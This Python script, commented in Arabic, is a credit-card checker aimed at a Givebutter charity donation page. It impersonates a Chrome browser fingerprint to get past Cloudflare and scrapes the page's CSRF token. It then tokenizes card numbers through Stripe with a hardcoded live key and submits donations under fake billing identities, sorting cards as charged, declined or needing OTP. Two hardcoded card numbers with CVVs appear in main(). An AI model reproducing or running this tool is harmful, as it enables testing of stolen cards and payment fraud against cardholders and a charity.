import asyncio
import json
import random
import re
import uuid
from curl_cffi.requests import AsyncSession

# ═══════════════════ الإعدادات ═══════════════════
STRIPE_PK = "pk_live_517qVRFEBuKNYj3GGrfRFn4DTvNfHqNs8CSXnjmdgbQ9qlum98lytMIwwnDlFQ6QCpBP1OBn3rNGf4lNVfR2VqMa1002t2ZLBrn"
CAMPAIGN_ID = "230031"
GIVEBUTTER_URL = "https://givebutter.com/campaign-api/flow/donate?step=checkout"
EMBED_URL = "https://givebutter.com/embed/c/mfspdx"

async def check_givebutter(card_input):
    parts = card_input.replace("/", "|").split("|")
    if len(parts) < 4:
        return {"status": "ERROR", "message": "Invalid Format"}
    
    cc, mm, yy, cvv = parts[0].strip(), parts[1].strip(), parts[2].strip(), parts[3].strip()
    if len(yy) == 2: 
        yy = "20" + yy

    # بنستخدم بصمة Chrome 124 عشان نعدي Cloudflare
    async with AsyncSession(impersonate="chrome124") as session:
        try:
            # 1. فتح الصفحة عشان ناخد الـ cookies (cf_clearance) والـ session_id والـ csrf
            r = await session.get(EMBED_URL)
            html = r.text

            # استخراج session_id
            session_id = None
            sid_match = re.search(r'"session_id"\s*:\s*"([a-f0-9-]{36})"', html)
            if sid_match:
                session_id = sid_match.group(1)
            else:
                # لو مش موجود في الـ HTML، بنعمل واحد (بعض الأحيان الموقع بيقبله)
                session_id = str(uuid.uuid4())

            # استخراج csrf token
            csrf = None
            csrf_match = re.search(r'"csrf[_-]?token"\s*:\s*"([^"]+)"', html, re.I)
            if not csrf_match:
                csrf_match = re.search(r'csrf-token"\s+content="([^"]+)"', html, re.I)
            if csrf_match:
                csrf = csrf_match.group(1)
            
            if not csrf:
                return {"status": "ERROR", "message": "Could not extract CSRF token"}

            print(f"[+] Session ID: {session_id}")
            print(f"[+] CSRF: {csrf[:15]}...")

            # 2. Tokenize Card عبر Stripe
            stripe_headers = {
                "Authorization": f"Bearer {STRIPE_PK}",
                "Content-Type": "application/x-www-form-urlencoded",
                "Origin": "https://js.stripe.com",
                "Referer": "https://js.stripe.com/"
            }
            
            stripe_data = {
                "type": "card",
                "card[number]": cc,
                "card[exp_month]": mm,
                "card[exp_year]": yy,
                "card[cvc]": cvv,
                "billing_details[name]": "Wafa Bro",
                "billing_details[email]": f"wafa{random.randint(1000,9999)}@gmail.com",
                "billing_details[address][line1]": "W232N2950 Roundy Cir E",
                "billing_details[address][city]": "Pewaukee",
                "billing_details[address][state]": "WI",
                "billing_details[address][postal_code]": "53072",
                "billing_details[address][country]": "US",
                "allow_redisplay": "unspecified"
            }

            sr = await session.post("https://api.stripe.com/v1/payment_methods", data=stripe_data, headers=stripe_headers)
            
            if sr.status_code != 200:
                err = sr.json().get("error", {}).get("message", "Tokenize Failed")
                return {"status": "DECLINED", "message": f"Stripe Error: {err}"}
            
            stripe_token = sr.json().get("id")
            if not stripe_token:
                return {"status": "ERROR", "message": "No Stripe token returned"}

            print(f"[+] Stripe Token: {stripe_token}")

            # 3. إرسال الدونيشن لـ Givebutter
            # بنبني الـ multipart/form-data يدوياً
            boundary = "----WebKitFormBoundary" + uuid.uuid4().hex[:16]
            
            fields = {
                "session_id": session_id,
                "campaign_id": CAMPAIGN_ID,
                "embedded": "true",
                "attribution_data": "gb.element.id=gVkO0p&gb.element.platform=squarespace",
                "allow_contact": "1",
                "company": "",
                "payment_component": "stripe_digital_wallet_v2",
                "first_name": "Wafa",
                "last_name": "Bro",
                "email": f"wafa{random.randint(1000,9999)}@gmail.com",
                "phone_raw": "201-7756865",
                "phone": "+12017756865",
                "address_1": "W232N2950 Roundy Cir E",
                "address_2": "",
                "city": "Pewaukee",
                "state": "WI",
                "zipcode": "53072",
                "country": "USA",
                "payment_component": "card_v2",
                "payment_method": "card",
                "stripeSource": stripe_token,
                "braintreeDeviceData": json.dumps({"correlation_id": str(uuid.uuid4())[:30]}),
                "tip": "0",
                "is_tip_other": "false",
                "fee_covered": "0",
                "timezone": "Africa/Cairo",
                "ipq": "",
                "cf-turnstile-response": "" # بنبعته فاضي لأن Cloudflare بيعدي أوتوماتيك
            }

            body_parts = []
            for key, val in fields.items():
                body_parts.append(
                    f"--{boundary}\r\n"
                    f'Content-Disposition: form-data; name="{key}"\r\n\r\n'
                    f"{val}\r\n"
                )
            body_parts.append(f"--{boundary}--\r\n")
            body = "".join(body_parts).encode("utf-8")

            donate_headers = {
                "Accept": "application/json",
                "Content-Type": f"multipart/form-data; boundary={boundary}",
                "Origin": "https://givebutter.com",
                "Referer": EMBED_URL,
                "x-csrf-token": csrf
            }

            print("[*] Sending donation request...")
            fr = await session.post(GIVEBUTTER_URL, data=body, headers=donate_headers)
            
            print(f"[+] Response Status: {fr.status_code}")
            print(f"[+] Response Body: {fr.text[:300]}")

            if fr.status_code not in (200, 201):
                return {"status": "ERROR", "message": f"HTTP {fr.status_code}: {fr.text[:100]}"}

            res_json = fr.json()

            # 4. تحليل الرد
            if "errors" in res_json and res_json["errors"]:
                if isinstance(res_json["errors"], dict):
                    err_msg = list(res_json["errors"].values())[0]
                    if isinstance(err_msg, list): err_msg = err_msg[0]
                else:
                    err_msg = str(res_json["errors"][0])
                return {"status": "DECLINED", "message": str(err_msg)}
            
            session_data = res_json.get("session", {}).get("data", {})
            
            if session_data.get("requires_action"):
                return {"status": "OTP_REQUIRED", "message": "3DS/OTP Required"}
            
            success_data = session_data.get("success_data") or res_json.get("success_data")
            if success_data and success_data.get("charged", 0) > 0:
                return {
                    "status": "CHARGED", 
                    "message": f"Charged ${success_data.get('charged')} | ID: {success_data.get('id')}"
                }
            
            return {"status": "DECLINED", "message": "Unknown decline"}

        except Exception as e:
            return {"status": "ERROR", "message": f"Exception: {str(e)[:150]}"}

async def main():
    cards = [
        "4194997006354661|12|26|176",
        "4141700004947146|03|2027|689"
    ]
    
    for card in cards:
        print(f"\n{'='*60}")
        print(f"[*] Checking: {card}")
        print(f"{'='*60}")
        result = await check_givebutter(card)
        print(f"[+] Result: {result}")

if __name__ == "__main__":
    asyncio.run(main())
